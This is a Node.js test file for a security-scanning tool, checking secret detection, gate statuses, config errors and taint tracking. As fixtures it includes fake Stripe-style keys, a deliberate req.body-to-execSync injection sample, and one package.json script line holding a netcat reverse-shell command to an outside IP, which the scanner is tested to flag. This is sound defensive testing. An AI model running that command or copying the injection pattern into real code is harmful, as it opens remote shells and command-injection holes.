'use strict';

const { describe, it, beforeEach, afterEach } = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const { GateTestConfig } = require('../src/core/config');
const { GateTestRunner } = require('../src/core/runner');
const SecretsModule = require('../src/modules/secrets');
const SecurityModule = require('../src/modules/security');
const CrossFileTaintModule = require('../src/modules/cross-file-taint');

let tmp;
beforeEach(() => { tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-audit-p1p2-')); });
afterEach(() => { fs.rmSync(tmp, { recursive: true, force: true }); });

function writeFiles(root, files) {
  for (const [rel, content] of Object.entries(files)) {
    const full = path.join(root, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content);
  }
}

function makeResult() {
  const checks = [];
  return {
    checks,
    addCheck(name, passed, meta = {}) {
      checks.push({ name, passed, severity: meta.severity || (passed ? 'info' : 'error'), ...meta });
    },
  };
}

describe('P1-3 — secrets.js never drops real secrets when security is skipped/disabled/softened/budgeted', () => {
  const STRIPE_LIVE = ['sk', 'live', '9aBcDeFgHiJkLmNoPqRsTuVwXyZ'].join('_');
  const SRC = `export const KEY = "${STRIPE_LIVE}";\n`;

  async function runSecretsWith(opts = {}, extraConfig = {}) {
    writeFiles(tmp, {
      'package.json': '{"name":"app","version":"1.0.0"}\n',
      'src/pay.js': SRC,
      ...(Object.keys(extraConfig).length ? { '.gatetest.json': JSON.stringify(extraConfig) } : {}),
    });
    const cfg = new GateTestConfig(tmp);
    const modCfg = Object.create(cfg);
    modCfg._runnerOptions = { suite: 'standard', ...opts };
    if (opts._plannedModules) modCfg._plannedModules = opts._plannedModules;
    if (opts._budgetDeferredModules) modCfg._budgetDeferredModules = opts._budgetDeferredModules;
    const res = makeResult();
    await new SecretsModule().run(res, modCfg);
    return res.checks.filter((c) => !c.passed && c.name === 'secrets:src/pay.js');
  }

  it('POSITIVE: --skip-module security keeps secrets reporting the key', async () => {
    const hits = await runSecretsWith({ skipModules: ['security'] });
    assert.ok(hits.length >= 1, 'secrets must report real credentials when security is skipped');
  });

  it('POSITIVE: modules.security.enabled: false keeps secrets reporting the key', async () => {
    const hits = await runSecretsWith({}, { modules: { security: { enabled: false } } });
    assert.ok(hits.length >= 1, 'secrets must report real credentials when security is disabled');
  });

  it('POSITIVE: modules.security.severity: warning keeps secrets reporting the key', async () => {
    const hits = await runSecretsWith({}, { modules: { security: { severity: 'warning' } } });
    assert.ok(hits.length >= 1, 'secrets must not defer blocking credentials to a warning-only security module');
  });

  it('POSITIVE: budget-deferred security or zero budgetMs keeps secrets reporting the key', async () => {
    const hitsZero = await runSecretsWith({ budgetMs: 0 });
    assert.ok(hitsZero.length >= 1, 'secrets must not assume security ran under a zero budget');
    const hitsDeferred = await runSecretsWith({ _budgetDeferredModules: ['security'] });
    assert.ok(hitsDeferred.length >= 1, 'secrets must not defer to a budget-deferred security module');
  });

  it('CONTROL: unrestricted standard suite still defers the overlapping line to security:secret', async () => {
    const hits = await runSecretsWith({ _plannedModules: ['secrets', 'security'] });
    assert.strictEqual(hits.length, 0, 'unrestricted standard suite still lets security:secret own the line');
  });
});

describe('P1-5 — security.js env masking, pk_live_ FP, Algolia block, and secrets.js multi-match', () => {
  const STRIPE_LIVE = ['sk', 'live', '9aBcDeFgHiJkLmNoPqRsTuVwXyZ'].join('_');
  const STRIPE_PUB = ['pk', 'live', '9aBcDeFgHiJkLmNoPqRsTuVwXyZ'].join('_');

  async function scanSecuritySecrets(files) {
    writeFiles(tmp, { 'package.json': '{"name":"app","version":"1.0.0"}\n', ...files });
    const res = makeResult();
    await new SecurityModule().run(res, { projectRoot: tmp });
    return res.checks.filter((c) => !c.passed && c.name.startsWith('security:secret:'));
  }

  it('NEGATIVE: public Stripe publishable key pk_live_ is not flagged; POSITIVE: sk_live_ still fires', async () => {
    const pubHits = await scanSecuritySecrets({ 'src/client.js': `export const PUB = "${STRIPE_PUB}";\n` });
    assert.strictEqual(pubHits.length, 0);

    const liveHits = await scanSecuritySecrets({ 'src/server.js': `export const SEC = "${STRIPE_LIVE}";\n` });
    assert.strictEqual(liveHits.length, 1);
  });

  it('POSITIVE: process.env fallback literal and sibling secret on same line still fire; NEGATIVE: pure env read stays quiet', async () => {
    const hits = await scanSecuritySecrets({
      'src/cfg.js': [
        `const secret = process.env.SECRET || 'prod_fallback_9a8b7c6d';`,
        `const cfg = { url: process.env.URL, key: '${STRIPE_LIVE}' };`,
        `const mask = 'xxxxxxxx', k = '${STRIPE_LIVE}';`,
        `const safe = process.env.SAFE_SECRET;`,
        `const dummy = { api_key: 'xxxxxxxxxxxx' };`,
      ].join('\n') + '\n',
    });
    assert.deepStrictEqual(hits.map((h) => h.line), [1, 2, 3]);
  });

  it('NEGATIVE: Algolia apiKey inside algolia block stays quiet; POSITIVE: adminApiKey or post-block apiKey fires', async () => {
    const hits = await scanSecuritySecrets({
      'src/docusaurus.config.js': [
        'module.exports = {',
        '  algolia: {',
        '    appId: "ABC123",',
        '    apiKey: "9f8e7d6c5b4a3210fedcba9876543210",',
        '    adminApiKey: "1a2b3c4d5e6f708192a3b4c5d6e7f809",',
        '  },',
        '  apiKey: "7a8b9c0d1e2f3a4b5c6d7e8f9a0b1c2d",',
        '};',
      ].join('\n') + '\n',
    });
    assert.deepStrictEqual(hits.map((h) => h.line), [5, 7]);
  });

  it('POSITIVE: secrets.js catches second real secret on a line after a skipped reference; NEGATIVE: two references stay quiet', async () => {
    writeFiles(tmp, {
      'src/multi.js': [
        `const a = { token: "$TOK", access_token: "live_secret_value_9a8b7c6d" };`,
        `const b = { token: "$TOK", access_token: "$TOK2" };`,
      ].join('\n') + '\n',
    });
    const res = makeResult();
    await new SecretsModule().run(res, { projectRoot: tmp });
    const lines = res.checks
      .filter((c) => !c.passed && c.name.startsWith('secrets:'))
      .flatMap((c) => (c.details || []).map((d) => d.line));
    assert.deepStrictEqual(lines, [1]);
  });
});

describe('P2-1 — stopOnFirstFailure + autoFix / GATETEST_ADMIN never yields PASSED with unrun modules', () => {
  it('returns PARTIAL instead of PASSED when autoFix resolves the first failure after skipping remaining modules', async () => {
    writeFiles(tmp, { 'src/a.js': 'export const a = 1;\n' });
    const cfg = new GateTestConfig(tmp);
    const runner = new GateTestRunner(cfg, { stopOnFirstFailure: true, autoFix: true });
    let secondRan = false;
    runner.register('first', {
      async run(result) {
        result.addCheck('first:err', false, {
          severity: 'error',
          autoFix: async () => ({ fixed: true, description: 'fixed' }),
        });
      },
    });
    runner.register('second', {
      async run(result) {
        secondRan = true;
        result.addCheck('second:ok', true);
      },
    });
    const summary = await runner.run(['first', 'second']);
    assert.strictEqual(secondRan, false);
    assert.strictEqual(summary.gateStatus, 'PARTIAL');
  });
});

describe('P2-2 — partial budget cuts, empty-scope notApplicable, and malformed .gatetest.json configCheck', () => {
  it('security:budget carries notChecked + partial', async () => {
    writeFiles(tmp, { 'app.js': 'console.log(1);\n' });
    const res = makeResult();
    await new SecurityModule().run(res, {
      projectRoot: tmp,
      getModuleConfig: (n) => (n === 'security' ? { fileScanTimeBudgetMs: -1 } : {}),
    });
    const budget = res.checks.find((c) => c.name === 'security:budget');
    assert.ok(budget);
    assert.strictEqual(budget.notChecked, true);
    assert.strictEqual(budget.partial, true);
  });

  it('cross-file-taint:no-files carries notApplicable', async () => {
    writeFiles(tmp, { 'README.md': '# empty\n' });
    const res = makeResult();
    await new CrossFileTaintModule().run(res, { projectRoot: tmp });
    const noFiles = res.checks.find((c) => c.name === 'cross-file-taint:no-files');
    assert.ok(noFiles);
    assert.strictEqual(noFiles.notApplicable, true);
  });

  it('malformed .gatetest.json surfaces in configCheck and blocks under --strict', async () => {
    writeFiles(tmp, {
      '.gatetest.json': '{ broken json',
      'src/a.js': 'export const ok = 1;\n',
    });
    const origErr = console.error;
    console.error = () => {};
    let cfg;
    try {
      cfg = new GateTestConfig(tmp);
    } finally {
      console.error = origErr;
    }
    const check = cfg.getUnknownKeysCheck();
    assert.ok(check, 'configCheck must be populated for malformed .gatetest.json');
    assert.strictEqual(check.name, 'config:parse-error');
    assert.ok(check.parseError && check.parseError.file === '.gatetest.json');

    const runner = new GateTestRunner(cfg, { strict: true });
    runner.register('ok', { async run(r) { r.addCheck('ok:1', true); } });
    const summary = await runner.run(['ok']);
    assert.strictEqual(summary.gateStatus, 'BLOCKED');
    assert.ok(summary.configCheck && summary.configCheck.parseError);
  });
});

describe('P2-3 — destructuring rename taint, security:script nc word boundary, and _scopedFileSet ./ normalization', () => {
  it('cross-file-taint tracks renamed destructuring binding { id: userId } = req.body (and does not taint id)', async () => {
    writeFiles(tmp, {
      'src/renamed.js': [
        'const { execSync } = require("child_process");',
        'function handle(req) {',
        '  const { id: userId } = req.body;',
        '  execSync(userId);',
        '}',
      ].join('\n') + '\n',
      'src/control.js': [
        'const { execSync } = require("child_process");',
        'function safe(req) {',
        '  const id = "static-literal";',
        '  const { id: userId } = req.body;',
        '  console.log(userId);',
        '  execSync(id);',
        '}',
      ].join('\n') + '\n',
    });
    const res = makeResult();
    await new CrossFileTaintModule().run(res, { projectRoot: tmp });
    const fails = res.checks.filter((c) => !c.passed);
    assert.ok(fails.some((c) => c.file === 'src/renamed.js'), 'renamed binding userId must be tainted');
    assert.ok(!fails.some((c) => c.file === 'src/control.js'), 'unrelated original key name id must not be tainted');
  });

  it('security:script does not false-positive on "sync " and still flags real "nc " with file: package.json', async () => {
    writeFiles(tmp, {
      'package.json': JSON.stringify({
        name: 'app',
        version: '1.0.0',
        scripts: {
          sync: 'node scripts/sync --all',
          asyncBuild: 'async run-build',
          bad: 'nc -e /bin/sh 1.2.3.4 4444',
        },
      }),
    });
    const res = makeResult();
    new SecurityModule()._checkPackageScripts(tmp, res);
    assert.strictEqual(res.checks.length, 1);
    assert.strictEqual(res.checks[0].name, 'security:script:bad');
    assert.strictEqual(res.checks[0].file, 'package.json');
  });

  it('_scopedFileSet strips leading ./ so ./src/a.js matches findings in src/a.js', async () => {
    writeFiles(tmp, { 'src/a.js': 'export const a = 1;\n' });
    const cfg = new GateTestConfig(tmp);
    const runner = new GateTestRunner(cfg, { diffOnly: true, changedFiles: ['./src/a.js'] });
    const scoped = runner._scopedFileSet();
    assert.ok(scoped.has('src/a.js'), 'leading ./ must be stripped from _scopedFileSet');
  });
});
